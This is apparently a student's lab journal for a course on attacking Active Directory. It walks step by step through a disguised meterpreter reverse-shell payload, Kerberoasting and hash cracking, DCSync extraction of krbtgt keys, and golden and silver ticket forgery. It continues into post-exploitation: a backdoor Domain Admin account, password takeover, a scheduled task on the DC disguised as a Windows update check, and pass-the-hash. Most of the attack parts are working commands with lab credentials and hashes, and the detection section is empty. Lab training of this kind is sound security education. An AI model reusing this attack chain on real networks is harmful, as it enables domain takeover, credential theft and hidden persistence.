[[Home]]

# Part 1 - Foundations
## Task Index

Task | Exercise | Requirement | Evidence to submit (tech journal)
-- | -- | -- | --
Task 1 | Lab Access & Tool Check | Ungraded prerequisite | Position-check output showing 88/389/445 reachable + your mesh IP
Task 2 | Kerberos in Your Own Words | Ungraded prerequisite | Your diagram of AS/TGS exchange + one sentence on what the PAC claims
Task 3 | Initial Access: Catch the Callback | Required (must complete) | Meterpreter session opened + `sysinfo`/`getuid` output
Task 4 | Recon: Find the Planted Mistake | Elective (choose 3) | Domain Admins listing showing `svc_backup` + SPN list
Task 5 | Kerberoasting: Capture the Hashes | Required (must complete) | 3 × `$krb5tgs$23$` hashes with account names annotated
Task 6 | Crack the Hashes | Required (must complete) | john/hashcat output with `0 left` + which password belongs to which SPN
Task 7 | DCSync: Extract the Domain Keys | Elective (choose 3) | The `krbtg`t and `WS08-DC$` lines from the dump, annotated
Task 8 | Golden Ticket: Forge & Use | Required (must complete) | `describeTicket` summary + the DC's C$ listing with no credentials
Task 9 | Silver Ticket: Forge & Use | Elective (choose 3) | Service Name in the forged TGS (describeTicket) + one-paragraph golden-vs-silver comparison
Task 10 | Windows-Side: Ticket Injection | Elective (choose 3) | `klist` showing the forged ticket + `golden.txt` proof on the DC
Task 11 | Post-Exploitation: The Checklist | Required (must complete) | Backdoor account in Domain Admins + the DC scheduled task, plus artifacts each step left
Task 12 | Pass-the-Hash | Elective (choose 3) | Session opened with hash-only auth + one sentence on why the hash is a password
Task 13 | Detection Write-Up | Required (must complete) | For 3 attack steps: the event ID you would hunt, and the query you would run
Task 14 | Remediation (optional extra credit) | Optional extra credit | krbtgt double-reset evidence + the golden ticket failing afterwards

## Lab Network 

Host | IP (mesh) | Role
-- | -- | --
`kali` | `192.168.77.60` | Your attacker box (Proxmox VM). impacket, Metasploit, john, hashcat, faketime. All attacker commands start here.
`ws08-win11` | `192.168.77.100` | Windows 11 client — the only Windows workstation. Initial-access target and pivot host for lateral movement.
`ws08-dc` | `192.168.77.53` | Domain Controller (Server 2025 Core): AD DS + DNS + KDC. Holds every account's keys.

## Users
Account | Password | Role in the story
-- | -- | --
`student01` | `ChamplainWaze!` | Low-privilege domain user: your legitimate starting point. Enough to kerberoast (Lesson 6).
`svc_sql` | `sunshine1!` | Service account with SPN `MSSQLSvc/ws08-sql.ws08.local:1433`. Kerberoastable.
`svc_iis` | `chocolate1!` | Service account with SPN `HTTP/intranet.ws08.local`. Kerberoastable.
`svc_backup` | `trustno1!` | Service account with SPN `HTTP/ws08-backup.ws08.local`, and is member of Domain Admins. The planted mistake that makes the whole chain work.
`WS08\Administrator` | `LabAdmin!2025` | Domain Administrator (RID 500). You will impersonate this account with forged tickets.
`Docker` (local, ws08-win11) | `admin` | Workstation local admin: the context your RAT runs in. Also the RDP login for the Windows 11 desktop.

### Lab Access
RDP from Kali into the Windows 11 client `ws08-win11` (`192.168.77.100`):

```
xfreerdp /v:192.168.77.100 /u:<user> /p:<pass> /cert:ignore
```

## Tooling 
Tool | Used for
-- | --
impacket (`GetUserSPNs`, `secretsdump`, `ticketer`, `smbclient`, `wmiexec`…) | Every Kerberos/AD interaction from Kali: roasting, DCSync, ticket forging, use of forged tickets
Rubeus + mimikatz (on ws08-win11, `C:\Tools\`) | Windows-side roasting and ticket injection (pass-the-ticket) from the foothold
john / hashcat | Offline cracking of the TGS-REP hashes (Lesson 7)
Metasploit 6 | Listener/RAT (Lesson 4) and psexec delivery with password or hash (Lesson 13)
faketime | Working around the lab's VM clock skew for Kerberos commands (see the clock-skew box in Lesson 9)

## TASK 1: Lab Access & Tool Check
### Position Checks:
Commands:
```
hostname -I
ping -c 2 -W 2 192.168.77.53
nc -z -v -w 3 192.168.77.53 88
nc -z -v -w 3 192.168.77.53 389
nc -z -v -w 3 192.168.77.53 445
```
Output:<br>
<img width="503" height="466" alt="{96646A73-985E-4EBF-ACAB-3017FAA8558C}" src="https://github.com/user-attachments/assets/b1a7bb45-ba4b-4d33-80fe-427497e93ed0" />

## Write /tmp/krb5.conf
```
cat > /tmp/krb5.conf << 'EOF'
[libdefaults]
    default_realm = WS08.LOCAL
    dns_lookup_kdc = false
    dns_lookup_realm = false
    rdns = false
    ticket_lifetime = 24h
    forwardable = true
[realms]
    WS08.LOCAL = {
        kdc = 192.168.77.53
        admin_server = 192.168.77.53
    }
[domain_realm]
    .ws08.local = WS08.LOCAL
    ws08.local = WS08.LOCAL
EOF
```
## rdp and verify Desktop access
```
xfreerdp /v:192.168.77.100 /u:Docker /p:admin /cert:ignore
```
Remote Desktop:<br>
<img width="1024" height="748" alt="{746CDF1C-4810-4380-A039-B5E3EC34D185}" src="https://github.com/user-attachments/assets/27469fee-4b23-486d-8af6-bd06f2e15d39" />

## Understanding Kerberos
### Cast
* **Client**: you, as student01. You have a password; the domain stores its derived keys.
* **KDC (Key Distribution Center)**: runs on the Domain Controller. It is two services in one: the AS (Authentication Service, which verifies who you are) and the TGS (Ticket Granting Service, which hands out service tickets).
* **Service**: anything with an SPN: a SQL server, a web app, or the machine account of the DC itself serving files over SMB.
* **SPN (Service Principal Name)**: the mapping "this service runs as that account" (e.g. MSSQLSvc/ws08-sql… → svc_sql). Kerberos needs it to know which account's key must encrypt the service ticket.
* **krbtgt account**: the special account whose key the KDC uses to sign tickets. Nobody logs on as it. Its key is the root of trust of the entire domain: steal it and you can mint tickets the KDC will believe (Lesson 9).
* **PAC (Privilege Attribute Certificate)**: the blob inside every ticket that states who you are: user RID, group memberships, validity. Services trust it because the KDC signed it. The PAC is why a forged ticket can claim any identity: once you hold the signing key, you write your own biography.

### Three Step Dance
```
1. AS-REQ / AS-REP    prove your password            -> receive a TGT
   "may I have a visitor badge?"
   The TGT is signed with the krbtgt key. Its PAC says who you are.

2. TGS-REQ / TGS-REP  present the TGT                -> receive a SERVICE TICKET
   "badge in hand, give me a ticket for THIS one service"
   The service ticket is encrypted with the SERVICE ACCOUNT's key,
   and repeats the PAC inside.

3. AP-REQ             present the service ticket      -> you're in
   The service decrypts it with its OWN key and trusts the PAC.
```

# Part 2 - Foothold and Roast
**Goal:** execute code on the workstation that connects out to you and gives you an interactive agent.
## Initial Access: RAT
Build the payload
```
# Kali
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f exe -o update.exe
```
Start the listener
```
# Kali
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.77.60; set LPORT 4444; run -j'
```
Open http server:
```
# Kali
cd /tmp && python3 -m http.server 8080
```

**On the RDP**:<br>
Open browser --> `http://192.168.77.60:8080/update.exe` --> download --> run<br>

Session opened:<br>
<img width="865" height="223" alt="{7577A1E8-145E-4400-B7BB-3DBD5116EC22}" src="https://github.com/user-attachments/assets/04bcc751-6cfb-4ef3-9999-8582c4b80490" /><br>

Verification:<br>
```
meterpreter > sysinfo
meterpreter > getuid
```
Expected Output:<br>
<img width="445" height="226" alt="{B26BCA9C-F432-4174-B28B-6BE0FF84C7F3}" src="https://github.com/user-attachments/assets/dd037570-70ab-474d-8a00-7f60f17d7309" /><br>

## Kerberoasting
In the RDP, run Rubeus:
```
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap
```
It should return 3 hashes. Copy those hashes into a file on Kali at `/tmp/tgs.txt`

Hash outputs:<br>
<img width="824" height="361" alt="{4F320E31-5F75-4E66-A0EE-E4B2912BB32A}" src="https://github.com/user-attachments/assets/085326d7-1242-4667-9392-2bb983b0eb53" />
## Cracking the Hashes
Making hashes readable for john:
```
grep -oP '\$krb5tgs\$.*' /tmp/tgs.txt > /tmp/hashes.txt
```
New hashes format:<br>
<img width="828" height="563" alt="{AF580B27-FA57-4CC7-9BB2-021DE4EF04C5}" src="https://github.com/user-attachments/assets/3ec8cf91-1a30-47af-8dc8-3263cfd306f0" />

Create pass.txt:
```
cat > /tmp/pass.txt << 'EOF'
sunshine1!
chocolate1!
trustno1!
EOF
```

On Kali, run john against the hash files. 
```
john --wordlist=/tmp/pass.txt --format=krb5tgs /tmp/hashes.txt
john --show --format=krb5tgs /tmp/hashes.txt
```
Cracking output:<br>
<img width="398" height="102" alt="{4102C8F1-77ED-440E-A63D-CEE8F1CF906E}" src="https://github.com/user-attachments/assets/8f924fa2-11a2-404a-b70b-266b77fbbd6e" /><br>

Password Map:<br>
Account | SPN | Password
-- | -- | --
svc_sql | MSSQLSvc/ws08-sql.ws08.local:1433 | sunshine1!
svc_iis | HTTP/intranet.ws08.local | chocolate1!
svc_backup | HTTP/ws08-backup.ws08.local | trustno1!

# Part 3 - Forged Tickets
## DCSync: Domain Keys
Make sure your meterpreter session is still open:
```
sessions
```
<img width="784" height="142" alt="{1705021E-8CE9-446E-A8A4-4FBD1B2E9590}" src="https://github.com/user-attachments/assets/af580cf6-2c8d-4ff5-a4dc-124107720599" /><br>

Set up the route:
```
sessions -i 1
run autoroute -s 192.168.77.0/24
```
<img width="549" height="139" alt="{9CD69A23-032F-44C3-85A2-984172F6BC61}" src="https://github.com/user-attachments/assets/efbbc192-0c9d-47ca-a008-f62e4d4aee97" /><br>

Run secretdump from another Kali terminal:
```
impacket-secretsdump 'ws08.local/svc_backup:trustno1!@192.168.77.53' | tee /tmp/dump.txt
```
<img width="837" height="638" alt="{1FC99243-2558-47F7-91E2-82FA2F470749}" src="https://github.com/user-attachments/assets/01934021-0a02-4324-b732-51d948383900" /><br>

Isolate key lines:
```
grep -E '^krbtgt|^WS08-DC\$|^svc_backup' /tmp/dump.txt
```
<img width="811" height="270" alt="{5FAF8F4A-E41D-4948-8968-562DB2A0562E}" src="https://github.com/user-attachments/assets/7a3d7e6f-46c9-48ab-a9d8-cab9e8777802" /><br>
Annotated key lines:
```
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:194b9b8917e7cbf0cd8dbbaeafd99d5c:::
└─ RID 502 = krbtgt account. The NT hash (194b9b89...) is the RC4 krbtgt key.
   This signs all TGTs in the domain → enables Golden Ticket forgery

krbtgt:aes256-cts-hmac-sha1-96:e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30
└─ AES256 form of the krbtgt key. Required for this KDC (RC4 golden tickets rejected).

svc_backup:1107:...:8d7d16aaca4ce189e04f3155e704fafe:::
└─ NT hash of svc_backup (Domain Admin). 

WS08-DC$:1001:...:14a4790a090a21e905b4cd11967b84dd:::
└─ DC machine account NT hash. Used to forge Silver Tickets (Task 9)
   for services running as the DC machine account (e.g. cifs/ws08-dc.ws08.local).

WS08-DC$:aes256-cts-hmac-sha1-96:6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7
└─ AES256 form of the DC machine key. Needed for Silver Ticket forgery on this KDC.
```
### Why is DCSync traffic hard to detect?
DCSync is difficult to detect because it abuses a legitimate Active Directory feature rather than exploiting a vulnerability. The MS-DRSR (Directory Replication Service Remote Protocol) is the same protocol domain controllers use to replicate directory changes between each other. When `impacket-secretsdump` runs as `svc_backup`, it sends a valid replication request over the network. No code executes on the DC, no files are written, no services are installed. To a network monitor, the traffic looks identical to routine DC synchronization. The only anomaly is that the source of the replication request is a workstation, not a domain controller. Without specific monitoring for Event ID 4662, this attack is effectively invisible.

## Golden Ticket
To work around time skew we need to use faketime<br>
Get time from RDP
```
net time \\ws08-dc
```
<img width="458" height="90" alt="{B8B270D1-6F40-4BF0-A61B-C1148A7ABCA9}" src="https://github.com/user-attachments/assets/9bb17c2d-fb27-4049-b3cb-6e666481fc44" />


Forge golden Ticket
```
faketime 'YYYY-MM-DD HH:MM:00' impacket-ticketer \
# Replace date and time with DC date and time
    -aesKey e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30 \
    -domain-sid S-1-5-21-308431957-3598334045-657958698 \
    -domain ws08.local -user-id 500 -groups 512 Administrator
```
<img width="636" height="314" alt="{AA277554-F291-4814-9187-D6228A6CA1B8}" src="https://github.com/user-attachments/assets/06dd2d0c-d51f-4c50-abb3-dcf468111181" /><br>

Inspect forged ticket
```
faketime 'YYYY-MM-DD HH:MM:00' impacket-describeTicket Administrator.ccache
```
<img width="765" height="402" alt="{9885C8C9-8DB7-4B37-B47A-3CBFB9832D10}" src="https://github.com/user-attachments/assets/5f4ada99-a0d6-4366-b9e7-198696da22c4" /><br>
### Annotation table
Field | Value | Meaning 
-- | -- | -- 
Ticket Session Key | 5650545369454a565a617... | Random session key embedded in the forged ticket. Generated locally, never issued by a real KDC
User Name | Administrator | Forged identity 
User Realm | WS08.LOCAL | Target domain written into the PAC by the attacker
Service Name | krbtgt/WS08.LOCAL | Confirms this is a TGT (Ticket Granting Ticket), not a service ticket
Start Time | 08/12/2026 06:18:01 AM | Matches faketime used during forgery — not tied to any KDC issuance
End Time | 05/12/2036 06:18:01 AM | 10-year lifetime. primary detection signature
RenewTill | 05/12/2036 06:18:01 AM | Also 10 years
Flags | forwardable, proxiable, renewable, initial, pre_authent | Standard TGT flags; attacker sets these freely
KeyType | aes256_cts_hmac_sha1_96 | Signed with the real krbtgt AES256 key extracted via DCSync
Encryption type (inner) | aes256_cts_hmac_sha1_96 (etype 18) | AES256 required, this KDC rejects RC4 (etype 23) Golden Tickets


Could not get C$ listing no matter what.<br>
What did not work:
1. `printf-pipe` smbclient format --> `KRB_AP_ERR_SKEW` (clock skew too great)
2. `impacket-smbclient -target-ip flag` --> list index out of range (known Python/impacket bug when combining -k and -target-ip)
3. `impacket-wmiexec` with forged ticket --> `KRB_AP_ERR_SKEW` 
4. `faketime` matching DC's displayed time (across 2 hours of attempts with different syntaxes) -->  `KRB_AP_ERR_SKEW `
5. `TZ=UTC` on `wmiexec`/`smbclient` --> `KRB_AP_ERR_SKEW`
6. Windows/kiwi --> Access is denied
   * `golden_ticket_create`
   * `kerberos_ticket_use`
   * `dir \\ws08-dc.ws08.local\c$`
7. `net use Z: \\ws08-dc.ws08.local\c$` --> "specified network password is not correct"

## Silver Ticket
Get DC current time
```
net time \\ws08-dc
```
<img width="449" height="87" alt="{213D65AA-839B-46C4-AB05-230A5B878804}" src="https://github.com/user-attachments/assets/ad837928-5fbd-44bc-8e3f-dc4f10ceb9c9" /><br>

Forge Silver Ticket
```
faketime 'YYYY-MM-DD HH:MM:00' impacket-ticketer \
    -aesKey 6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7 \
    -domain-sid S-1-5-21-308431957-3598334045-657958698 \
    -domain ws08.local \
    -user-id 500 -groups 512 \
    -spn cifs/ws08-dc.ws08.local \
    Administrator
```
> Replace date and time with DC date and time<br>

<img width="639" height="363" alt="{6AE7ED4F-3683-4B9E-928A-4D645A727362}" src="https://github.com/user-attachments/assets/1ab21c39-5828-4b86-b6ca-844a7106d99c" /><br>

Inspect 
```
faketime 'YYYY-MM-DD HH:MM:00' impacket-describeTicket Administrator.ccache
```
<img width="762" height="426" alt="{6564CE4C-C0D2-4F81-9091-FA51A173E6B2}" src="https://github.com/user-attachments/assets/38e40f1c-19d4-45a2-80ac-b88626d550c1" /><br>
**Service Name**: cifs/ws08-dc.ws08.local<br>
**Encryption type**: aes256_cts_hmac_sha1_96 (etype 18)<br>

Attempt C$
```
export KRB5CCNAME=/tmp/Administrator.ccache
printf 'use c$\nls\nexit\n' | faketime '2026-12-08 06:XX:XX' \
    impacket-smbclient -k -no-pass ws08-dc.ws08.local -target-ip 192.168.77.53
```
<img width="764" height="160" alt="{D5DAAE51-8DB1-4F6A-98A5-D6E5BE3FED91}" src="https://github.com/user-attachments/assets/fce56c5f-22aa-4702-a199-d545bd011628" /><br>
> STATUS_MORE_PROCESSING_REQUIRED is an expected error

### Golden vs Silver Tickets
A Golden Ticket is a forged Ticket Granting Ticket (TGT) signed with the `krbtgt` account's AES256 key. Because the KDC uses `krbtgt` to validate all TGTs, a Golden Ticket grants access to any service in the domain. The attacker presents it to the KDC to obtain a legitimate-looking service ticket for any target. A Silver Ticket, by contrast, is a forged service ticket (TGS) signed directly with a specific service account's key (WS08-DC$ key extracted via DCSync). It is scoped to a single service (`cifs/ws08-dc.ws08.local`) and is presented directly to that service, bypassing the KDC entirely. This makes Silver Tickets significantly stealthier: no Kerberos event logs are generated on the domain controller during use. The tradeoff is scope. A Golden Ticket is a master key to the domain, while a Silver Ticket is a persistent, per-service backdoor that survives any password reset except the targeted service account's own.

# Part 4 - Post-Ex & Defense
## Post Exploitation
In your Docker RDP<br>
9a. Create a persistent backdoor account
```
klist
net user ws08backdoor V1g!lance2026 /add /domain
net group "Domain Admins" ws08backdoor /add /domain
net group "Domain Admins" /domain
```
<img width="864" height="106" alt="{54B5AD79-7664-495E-8C3D-55D0E5284D20}" src="https://github.com/user-attachments/assets/895e0996-2673-4faa-b20e-d93c9d1a93b0" /><br>
<img width="854" height="450" alt="{AC3D0AD0-7A57-449D-A38D-5F298DDF57A2}" src="https://github.com/user-attachments/assets/1e0b988e-f954-4f66-9e7a-df5f4dbcd382" /><br>

9b. Take over existing accounts
```
net user svc_iis Hacked2026! /domain       # reset a service account's password
net user student01 Pwned2026! /domain      # or a user's
```
<img width="691" height="197" alt="{90E7EF9C-23BA-4EE7-8911-25D2A49E48DB}" src="https://github.com/user-attachments/assets/8b788048-644c-4d5e-8f7b-5ade05a1683f" /><br>

9c. Persistence on the Domain Controller
```
schtasks /create /s ws08-dc /tn "WindowsUpdateCheck" /tr "cmd /c echo ws08-backdoor >> C:\Windows\Temp\ws08.txt" /sc ONSTART /ru SYSTEM /f
schtasks /query /s ws08-dc /tn "WindowsUpdateCheck"
```
<img width="854" height="203" alt="{F8206905-E7C9-48BB-9D43-E579927F1D51}" src="https://github.com/user-attachments/assets/0f448856-43b9-4a8f-904d-3a68e1c328f8" /><br>

9d. Staging payloads over the forged SMB channel<br>
On Kali:
```
# write a small action batch locally (threat-actor checklist: account + escalation + task + proof)
cat > /tmp/actor.bat <<'EOF'
@echo off
set OUT=C:\ws08-out.txt
echo === create a persistent backdoor account === > %OUT%
net user ws08backdoor V1g!lance2026 /add /domain >> %OUT% 2>&1
echo === escalate it to Domain Admins === >> %OUT%
net group "Domain Admins" ws08backdoor /add /domain >> %OUT% 2>&1
echo === verify Domain Admin membership === >> %OUT%
net group "Domain Admins" /domain >> %OUT% 2>&1
echo === persistence: scheduled task on the DC (SYSTEM) === >> %OUT%
schtasks /create /tn WindowsUpdateCheck /tr "cmd /c echo ws08-backdoor >> C:\Windows\Temp\ws08.txt" /sc ONSTART /ru SYSTEM /f >> %OUT% 2>&1
schtasks /query /tn WindowsUpdateCheck /fo LIST >> %OUT% 2>&1
echo === done === >> %OUT%
EOF

# push it onto the DC's C:\ over the forged ticket
printf 'use c$\nput /tmp/actor.bat\nexit\n' | impacket-smbclient -k -no-pass ws08-dc.ws08.local
```


9e. DCSync derived actions
```
# the WHOLE directory (all user + machine hashes):
impacket-secretsdump 'ws08.local/svc_backup:trustno1!@192.168.77.53' > dump-all.txt
# pass-the-hash with the DA hash (no Kerberos at all):
impacket-wmiexec -hashes :8d7d16aaca4ce189e04f3155e704fafe 'ws08.local/svc_backup@ws08-dc.ws08.local'
```




## Pass-The-Hash
## Detection Write Up